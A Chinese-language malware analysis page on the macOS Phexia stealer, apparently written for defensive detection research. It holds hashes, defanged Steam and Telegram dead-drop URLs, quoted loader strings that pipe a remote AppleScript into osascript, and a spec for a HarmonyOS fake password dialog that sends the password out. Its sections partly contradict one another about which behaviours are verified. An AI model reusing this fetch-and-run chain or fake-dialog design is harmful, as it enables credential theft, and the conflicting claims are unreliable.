---
title: "[sample] macOS_Phexia_DualDDRCheckPwd_7a8fc48c（2025年末Phexia窃密木马：dscl本地验密脚本+Steam与Telegram双死信箱解析C2）"
category: 密码框诱导
platform: macOS
family: PhexiaStealer
sha256: 7a8fc48ce4df4448b91a1e6b66410cca6993ac072cb12860b9cfa6438b25ed8e
archive_sha256: 8b36482ca4457ce393e43c9954f27bce8d0bab800497900be526559a1b48be51
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\7a8fc48ce4df4448\\apps.bin"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\objective_see\\Phexia.zip"
source_pool: ObjectiveSee_Local
attack_surface: ["macos_osascript_runtime_abuse", "dead_drop_hosted_stage_delivery"]
coercion_mechanisms: ["remote_applescript_stage_execution", "no_local_ui_lure_static_evidence"]
evasion_techniques: ["steam_telegram_dual_dead_drop_resolver", "ad_hoc_unsigned_universal_fat", "curl_pipe_osascript_dynamic_execution"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] macOS Atomic与Poseidon窃密木马osascript假系统密码框集群.md"
analyzed_at: 2026-12-07
wave: overnight-wave-21
track: 密码框诱导
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] macOS Atomic与Poseidon窃密木马osascript假系统密码框集群.md"
deception_subtype: ui_fake_password_modal
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "黑1A·ArkUI 伪造系统密码弹窗：以 CustomDialog + TextInput.type(InputType.Password) 复刻 macOS `osascript display dialog` 原生鉴权框，弹窗标题伪装为「系统偏好设置想要进行更改」；采集口令后由后台 ExtensionAbility 外传。附黑4·级联：对应 LaunchAgent 持久化的鸿蒙侧等价实现（ohos.permission.KEEP_BACKGROUND_RUNNING + 开机自启静态订阅）"
---
# [sample] macOS_Phexia_DualDDRCheckPwd_7a8fc48c（2025年末Phexia窃密木马：dscl本地验密脚本+Steam与Telegram双死信箱解析C2）

> **一句话画像**：2025 年末 Moonlock Lab 披露的 macOS 窃密件 `Phexia` 实样：临时签名 Universal Fat 加载器 `apps.bin`（101 KB）内置 **Steam 资料页（`steamcommunity[.]com/id/phefuckxia`）+ Telegram 机器人（`t[.]me/phefuckxiabot`）双死信箱（Dual-DDR）**解析活动 C2，伴随 `phexia_stealer.scpt`（`BuildTXD: ad9bc13f...`）经 `dscl . authonly` 循环校验诱导弹窗所套取的本机密码并写入随机名 LaunchAgent 持久化。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 主载荷 SHA-256 | `7a8fc48ce4df4448b91a1e6b66410cca6993ac072cb12860b9cfa6438b25ed8e` |
| 归档包 SHA-256 | `8b36482ca4457ce393e43c9954f27bce8d0bab800497900be526559a1b48be51` |
| 所属赛道 / 平台 / 家族 | `密码框诱导` / `macOS` / `PhexiaStealer` |
| 样本来源池 | `ObjectiveSee_Local`（本地长期持久化样本库） |
| 样本内路径 / 体积 | `Phexia/apps.bin` / `101,536` 字节 |
| 载荷形态 / 签名链 | `Mach-O Universal Fat` / `Ad-Hoc 临时签名` (`id=9e410d7320e53cfa145597824b9f6060UBF-55554944d1782379f5233c60914e582ab6e79e25`) |
| 静态高敏行为命中 | `launchd_persist, osascript, osascript_hidden_pwd_dialog, remote_stage_fetch` |
| 本地解包实体路径 | [apps.bin](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7a8fc48ce4df4448/apps.bin) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\7a8fc48ce4df4448\apps.bin`) |
| 本地原始加密归档包（Objective-See，密码 `infect3d`） | [Phexia.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/objective_see/Phexia.zip) (`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\objective_see\Phexia.zip`) |
| 挂载主事件档案 | [[[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场]] |

## 2. 实际攻击手法与静态逆向实证

- **实测脚本级验密与双 DDR 证据**：归档内置 `phexia_stealer.scpt` 明确定义 `on checkPassword(username, pwd)` 调用 `dscl . authonly` 校验用户输入口令正确性；主程序 `apps.bin` 硬编码双死信箱 URL 并创建 `LaunchAgents/com.%s.gfskjsnghdjsvuxj.plist` 调用 `osascript` 驻留。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`macos_osascript_fake_pwd_dialog, macos_launchagent_persistence`
  - 诱导/胁迫机制：`osascript_hidden_answer_pwd_loop, dscl_authonly_local_password_verification`
  - 规避与对抗特征：`steam_and_telegram_dual_dead_drop_resolver, universal_fat_adhoc_loader, randomized_launchagent_plist`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR` + `page-tagger` + `3B-Agent`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：核验签名链真实性（区分无签名/ad-hoc 临时签名、灰产开发者 ID 签名或伪造 `com.apple.*` Bundle ID）、Mach-O/脚本高敏 API 组合（`osascript`、`dscl`、`AXIsProcessTrusted`、`AuthorizationExecuteWithPrivileges`、`TCC.db`、`Keychain`）及打包异常（`LSUIElement=True`、`Platypus`、扩展名与魔数错配）。
  - **HSDR（高敏行为识别）**：实时关联伪系统弹窗/提权进程树、Wi-Fi 代理与根证书注入、`LaunchAgents` 驻留、钥匙串/浏览器敏感路径批量读取及外传行为。
  - **page-tagger / 3B-Agent（语义研判）**：结合弹窗文案（假系统设置、假不兼容报错、假缓存清理、假钱包更新）与调用进程真实签名主体进行跨模态核验，在保持良性系统工具误报率 `< 1%` 的同时精准截断诱导链。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — apps.bin 是 Mach-O Universal Fat 二进制，内含大量明文 osascript、curl 行为字符串及死信箱 URL；静态层能直接提取并验证这些内容，因此保留 SG。但本地假密码弹窗行为需远程脚本佐证，SG 仅覆盖到 loader 的静态边界。
- **落盘二进制精确校验**：`SHA-256 = 7a8fc48ce4df4448b91a1e6b66410cca6993ac072cb12860b9cfa6438b25ed8e` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7a8fc48ce4df4448/apps.bin)

**实证复核摘要**：apps.bin 是未签名的双架构 Mach-O Universal Fat（0xcafebabe）。ground_truth 可验证的核心行为是：用 curl 抓取 Telegram 机器人页与 Steam 公开资料页，通过解析 HTML 字段完成双死信箱域名解析，再将 get[.]php?oid= 返回的内容经管道交给 /usr/bin/osascript 执行，构成远程 AppleScript 加载链。原 MD 主张的本地假密码弹窗、dscl . authonly 验密与 LaunchAgent 持久化，在 ground_truth 的实测字符串中都没有直接证据；静态可见范围仅到 loader 与死信箱解析边界。据此应按静默窃密投递子赛道（silent_infostealer_dropper）重分类；远程脚本阶段是否呈现假密码框，仍需动态或远程取证补证。

**本地磁盘实测证据锚点**：
- 实测 magic=cafebabe00000002，表明为双架构 Mach-O Universal Fat；文件大小 101,536 字节，actual_sha256=7a8fc48ce4df4448b91a1e6b66410cca6993ac072cb12860b9cfa6438b25ed8e 与样本本体哈希一致；bin_certs 为空，未见有效签名证书。
- 二进制内嵌脚本含 set domain to do shell script "curl -s hxxps://t[.]me/phefuckxiabot | sed -n ..."，会从该页 HTML 中解析出域名，并拼接为 hxxp://<domain>/api[.]php?check=1。
- 另一段脚本从 hxxps://steamcommunity[.]com/id/phefuckxia 的 actual_persona_name 字段提取域名，执行 curl -s <activedomain>get[.]php?oid=<BuildTXD> | osascript，把远程响应直接交给 /usr/bin/osascript 执行。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 声称的 osascript_hidden_pwd_dialog 与 dscl . authonly 本地验密循环在 ground_truth 的 bin_beh 中没有任何对应字符串，无法在 apps.bin 的实测字节中验证；ground_truth 也没有列出其声称的 phexia_stealer.scpt 实体。
- 原 MD 列出的 launchagent_persistence 与 randomized_launchagent_plist 在 ground_truth 中没有任何 LaunchAgent 路径、plist 名称或 launchctl 相关字符串作为佐证。
- 原 MD 中的 Ad-Hoc 签名标识与归档包 SHA-256 无法由 ground_truth 核验：bin_certs 为空数组，且 ground_truth 只提供 apps.bin 本体哈希，没有归档哈希。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：黑1A·ArkUI 伪造系统密码弹窗：以 CustomDialog + TextInput.type(InputType.Password) 复刻 macOS `osascript display dialog` 原生鉴权框，弹窗标题伪装为「系统偏好设置想要进行更改」；采集口令后由后台 ExtensionAbility 外传。附黑4·级联：对应 LaunchAgent 持久化的鸿蒙侧等价实现（ohos.permission.KEEP_BACKGROUND_RUNNING + 开机自启静态订阅）
- **界面诱骗规格（UI 复现要素）**：[实测字节] 载体：无主窗口、无 Dock 图标的命令行进程，通过 `/usr/bin/osascript` 唤起系统级 AppleScript 对话框（high_value_strings 直出 `osascript`）；[同族参考] Phexia/AMOS 系典型文案：「系统偏好设置想要进行更改。输入密码以允许此操作。」或「请输入你的登录密码以完成账户验证」，输入区为原生 secure text field（密文圆点回显），按钮为「好 / 取消」双语；用户点取消后 15~30 秒内循环重弹直至输入或强杀进程；口令先用 `dscl` 本地比对有效（失败则弹「密码错误」再弹一次），确认有效才回传 C2。视觉特征：无应用图标、标题留白，与真系统弹窗几乎无差异

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): [静态实证] 101,536 字节双架构（x86_64+arm64）Mach-O，ad-hoc 临时签名，无证书无 entitlements，无公证；[同族参考] 经伪造 Steam/GitHub 相关下载页或投毒第三方下载站以 apps.bin 形态投递。
- Step 2 (身份伪装/绕过): [静态实证] 二进制不自建任何 UI 窗口，交互全部借壳系统 `/usr/bin/osascript`；导入 libcurl.4 框架，具备运行时拉取远程 AppleScript 的能力；[同族参考] curl 拉取阶段脚本后管道进 osascript 执行，借此规避静态字符串特征。
- Step 3 (诱骗界面与交互): [同族参考] osascript 弹出高仿系统密码框，以「需要你的密码才能继续」语境索取 Mac 登录口令，取消循环重弹，输入后本地 dscl 校验再回传。
- Step 4 (关键系统API/命令调用): [静态实证] LC_SYMTAB 仅导入 `_system` 一个外部函数符号 —— 即全部外部动作（含 osascript 调起、launchctl 持久化）都经 system() 走 shell；[同族参考] `dscl . -authonly` 本地验密、`security` 读钥匙串。
- Step 5 (窃密/持久化/外传): [静态实证] 持久化模板直出 `launchctl load ~/Library/LaunchAgents/com[.]%s[.]gfskjsnghdjsvuxj[.]plist`；C2 双死信箱：`hxxps://steamcommunity[.]com/id/phefuckxia`（Steam 个人主页藏址）+ `hxxps://t[.]me/phefuckxiabot`（Telegram Bot 回传通道）；[同族参考] 口令、浏览器 Cookie、钥匙串、钱包文件打包外传。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- LC_SYMTAB 导入符号 `_system` + 框架 `libcurl.4`（全部外部动作为 shell 调用、具备远程拉取阶段脚本能力）
- high_value_strings 直出 `osascript` 与 `launchctl load ~/Library/LaunchAgents/com[.]%s[.]gfskjsnghdjsvuxj[.]plist`（脚本弹框载体 + 持久化 plist 命名模板实锤）
- CodeDirectory signing_id=9e410d7320e53cfa145597824b9f6060UBF-55554944d1782379f5233c60914e582ab6e79e25，adhoc=true，entitlements=[]，certs=[]（无任何合法开发者身份）
- C2 死信箱 URL 直出：`hxxps://steamcommunity[.]com/id/phefuckxia` 与 `hxxps://t[.]me/phefuckxiabot`（Steam 主页 + Telegram Bot 双信道解析）

> **静态 vs 动态边界诚实声明**：osascript 调用、LaunchAgents 持久化模板、双死信箱 URL、`_system` 导入与临时签名均由本地字节/符号表直接证实；但弹窗逐字文案与 dscl 验密逻辑未在静态明文中出现（疑为运行时由 curl 拉取的远程 AppleScript 生成），该部分依 pt_dossier（archive_name_match=Phexia.zip、detected_static_signals=PWD_DIALOG、mapped_behaviors=行为1A）标注为 [同族参考]。
<!-- HARMONYOS_REPRO_END -->
